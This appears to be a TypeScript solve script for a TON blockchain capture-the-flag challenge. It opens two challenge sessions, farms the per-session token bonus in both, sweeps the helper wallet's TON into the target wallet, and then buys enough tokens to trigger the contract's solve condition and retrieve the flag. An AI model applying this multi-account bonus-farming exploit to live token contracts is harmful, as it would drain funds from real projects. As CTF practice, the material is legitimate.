import net from 'node:net';
import tls from 'node:tls';
import { createHash } from 'node:crypto';
import { Address, beginCell, Cell, internal, OpenedContract, SendMode, toNano } from '@ton/core';
import { keyPairFromSeed } from '@ton/crypto';
import { TonClient, WalletContractV3R2 } from '@ton/ton';

const OP_PLAYER_BONUS = 0x13370002;
const OP_BUY = 0x13370003;
const OP_SELL = 0x13370004;
const OP_SOLVE = 0x13370005;
const OP_ASK_TO_TRANSFER = 0x0f8a7ea5;

type SessionInfo = {
    uuid: string;
    challenge: Address;
    api: string;
    walletId: number;
    seed: Buffer;
};

type ChainContext = SessionInfo & {
    client: TonClient;
    keyPair: ReturnType<typeof keyPairFromSeed>;
    wallet: OpenedContract<WalletContractV3R2>;
};

function arg(name: string, fallback?: string) {
    const prefix = `--${name}=`;
    return process.argv.find((item) => item.startsWith(prefix))?.slice(prefix.length) ?? process.env[name.toUpperCase().replace(/-/g, '_')] ?? fallback;
}

function sleep(ms: number) {
    return new Promise((resolve) => setTimeout(resolve, ms));
}

function solvePow(prefix: string, difficulty: number) {
    for (let i = 0;; i++) {
        const suffix = i.toString(36);
        const digest = createHash('sha256').update(prefix + suffix).digest('hex');
        if (digest.startsWith('0'.repeat(difficulty))) {
            return suffix;
        }
    }
}

function parseSession(output: string): SessionInfo {
    const uuid = output.match(/uuid: ([0-9a-f-]+)/i)?.[1];
    const challenge = output.match(/challenge contract: ([^\s]+)/)?.[1];
    const api = output.match(/api v2: ([^\s]+)/)?.[1];
    const walletId = output.match(/your wallet id: (\d+)/)?.[1];
    const seed = output.match(/seed: ([0-9a-f]+)/i)?.[1];

    if (!uuid || !challenge || !api || !walletId || !seed) {
        throw new Error(`could not parse session:\n${output}`);
    }

    return {
        uuid,
        challenge: Address.parse(challenge),
        api,
        walletId: Number(walletId),
        seed: Buffer.from(seed, 'hex'),
    };
}

async function ncConversation(host: string, port: number, mode: 'new' | 'flag', uuid?: string) {
    return new Promise<string>((resolve, reject) => {
        const useSsl = arg('nc-ssl', '0') === '1';
        const socket = useSsl
            ? tls.connect({
                host,
                port,
                servername: host,
                rejectUnauthorized: false,
            })
            : net.createConnection({ host, port });
        let buffer = '';
        let sentAction = false;
        let sentPow = false;
        let sentUuid = false;

        socket.setEncoding('utf8');
        socket.on('data', (chunk) => {
            buffer += chunk;

            if (!sentAction && buffer.includes('action? ')) {
                sentAction = true;
                socket.write(mode === 'new' ? 'new\n' : 'flag\n');
                return;
            }

            const pow = buffer.match(/sha256\("([0-9a-f]+)" \+ YOUR_INPUT\) must start with (\d+) bytes zeros/);
            if (mode === 'new' && !sentPow && pow && buffer.includes('YOUR_INPUT = ')) {
                sentPow = true;
                socket.write(`${solvePow(pow[1], Number(pow[2]))}\n`);
                return;
            }

            if (mode === 'flag' && !sentUuid && buffer.includes('uuid? ')) {
                if (!uuid) {
                    socket.destroy(new Error('missing uuid for flag request'));
                    return;
                }
                sentUuid = true;
                socket.write(`${uuid}\n`);
            }
        });
        socket.on('end', () => resolve(buffer));
        socket.on('error', reject);
        socket.setTimeout(180_000, () => {
            socket.destroy(new Error(`nc timeout:\n${buffer}`));
        });
    });
}

async function createSession(host: string, port: number) {
    return parseSession(await ncConversation(host, port, 'new'));
}

function openContext(session: SessionInfo): ChainContext {
    const client = new TonClient({ endpoint: `${session.api.replace(/\/$/, '')}/jsonRPC` });
    const keyPair = keyPairFromSeed(session.seed);
    const wallet = client.open(WalletContractV3R2.create({
        workchain: -1,
        publicKey: keyPair.publicKey,
        walletId: session.walletId,
    }));
    return { ...session, client, keyPair, wallet };
}

function playerBonusBody() {
    return beginCell().storeUint(OP_PLAYER_BONUS, 32).endCell();
}

function buyBody(amount: bigint) {
    return beginCell().storeUint(OP_BUY, 32).storeCoins(amount).endCell();
}

function payload(op: number) {
    return beginCell().storeUint(op, 32).endCell();
}

function askToTransferBody(amount: bigint, recipient: Address, forwardPayload: Cell) {
    return beginCell()
        .storeUint(OP_ASK_TO_TRANSFER, 32)
        .storeUint(0, 64)
        .storeCoins(amount)
        .storeAddress(recipient)
        .storeAddress(null)
        .storeMaybeRef(null)
        .storeCoins(toNano('0.02'))
        .storeSlice(forwardPayload.beginParse())
        .endCell();
}

async function waitSeqno(ctx: ChainContext, previous: number) {
    for (let i = 0; i < 60; i++) {
        const seqno = await ctx.wallet.getSeqno();
        if (seqno > previous) {
            return seqno;
        }
        await sleep(1500);
    }
    throw new Error('wallet seqno did not increase');
}

async function waitFor<T>(label: string, fn: () => Promise<T>, accept: (value: T) => boolean) {
    let lastError: unknown;
    for (let i = 0; i < 80; i++) {
        try {
            const value = await fn();
            if (accept(value)) {
                return value;
            }
        } catch (error) {
            lastError = error;
        }
        await sleep(1500);
    }
    throw new Error(`timed out waiting for ${label}${lastError instanceof Error ? `: ${lastError.message}` : ''}`);
}

async function sendFromWallet(ctx: ChainContext, to: Address, value: bigint, body: Cell, sendMode?: SendMode) {
    const seqno = await ctx.wallet.getSeqno();
    await ctx.wallet.sendTransfer({
        seqno,
        secretKey: ctx.keyPair.secretKey,
        sendMode,
        messages: [internal({ to, value, bounce: true, body })],
    });
    await waitSeqno(ctx, seqno);
}

async function sweepWallet(ctx: ChainContext, to: Address) {
    const seqno = await ctx.wallet.getSeqno();
    await ctx.wallet.sendTransfer({
        seqno,
        secretKey: ctx.keyPair.secretKey,
        sendMode: SendMode.CARRY_ALL_REMAINING_BALANCE + SendMode.DESTROY_ACCOUNT_IF_ZERO,
        messages: [internal({ to, value: 0n, bounce: false, body: Cell.EMPTY })],
    });
    await waitSeqno(ctx, seqno).catch(() => undefined);
}

async function minter(ctx: ChainContext) {
    const result = await ctx.client.runMethod(ctx.challenge, 'minter');
    return result.stack.readAddress();
}

async function jettonWallet(ctx: ChainContext, owner: Address) {
    const m = await minter(ctx);
    const result = await ctx.client.runMethod(m, 'get_wallet_address', [
        { type: 'slice', cell: beginCell().storeAddress(owner).endCell() },
    ]);
    return result.stack.readAddress();
}

async function jettonBalance(ctx: ChainContext, owner: Address) {
    const jw = await jettonWallet(ctx, owner);
    const result = await ctx.client.runMethod(jw, 'get_wallet_data');
    return result.stack.readBigNumber();
}

async function claimBonus(ctx: ChainContext) {
    const jw = await jettonWallet(ctx, ctx.wallet.address);
    await sendFromWallet(ctx, ctx.challenge, toNano('0.30'), playerBonusBody());
    const balance = await waitFor('bonus token balance', async () => {
        const result = await ctx.client.runMethod(jw, 'get_wallet_data');
        return result.stack.readBigNumber();
    }, (value) => value >= 50n);
    console.log(`[+] ${ctx.uuid} bonus balance: ${balance}`);
}

async function sellHelperBonus(ctx: ChainContext) {
    const jw = await jettonWallet(ctx, ctx.wallet.address);
    await sendFromWallet(ctx, jw, toNano('0.25'), askToTransferBody(50n, ctx.challenge, payload(OP_SELL)));
    await waitFor('helper sell payout', () => ctx.client.getBalance(ctx.wallet.address), (value) => value > toNano('99'));
    console.log(`[+] helper wallet after sell: ${await ctx.client.getBalance(ctx.wallet.address)} nanoTON`);
}

async function buyTargetTokens(ctx: ChainContext) {
    await sendFromWallet(ctx, ctx.challenge, toNano('100.20'), buyBody(50n));
    const balance = await waitFor('target token balance >= 100', () => jettonBalance(ctx, ctx.wallet.address), (value) => value >= 100n);
    console.log(`[+] target token balance: ${balance}`);
}

async function solveTarget(ctx: ChainContext) {
    const jw = await jettonWallet(ctx, ctx.wallet.address);
    await sendFromWallet(ctx, jw, toNano('0.25'), askToTransferBody(100n, ctx.challenge, payload(OP_SOLVE)));
    await waitFor('isSolved()', async () => {
        const result = await ctx.client.runMethod(ctx.challenge, 'isSolved');
        return result.stack.readBoolean();
    }, (value) => value);
    console.log('[+] target is solved');
}

async function main() {
    const host = arg('nc-host', '127.0.0.1')!;
    const port = Number(arg('nc-port', '1337'));

    console.log('[+] creating target instance');
    const target = openContext(await createSession(host, port));
    console.log(`[+] target uuid: ${target.uuid}`);
    console.log(`[+] target challenge: ${target.challenge.toString()}`);
    console.log(`[+] target wallet: ${target.wallet.address.toString()}`);

    await claimBonus(target);

    console.log('[+] creating helper instance');
    const helper = openContext(await createSession(host, port));
    console.log(`[+] helper uuid: ${helper.uuid}`);
    console.log(`[+] helper wallet: ${helper.wallet.address.toString()}`);

    await claimBonus(helper);
    await sellHelperBonus(helper);

    const beforeSweep = await target.client.getBalance(target.wallet.address);
    console.log('[+] sweeping helper TON to target');
    await sweepWallet(helper, target.wallet.address);
    await waitFor('target funded by helper', () => target.client.getBalance(target.wallet.address), (value) => value > beforeSweep + toNano('98'));
    console.log(`[+] target wallet after sweep: ${await target.client.getBalance(target.wallet.address)} nanoTON`);

    await buyTargetTokens(target);
    await solveTarget(target);

    const flagOutput = await ncConversation(host, port, 'flag', target.uuid);
    console.log(flagOutput.trim());
}

main().catch((error) => {
    console.error(error);
    process.exit(1);
});
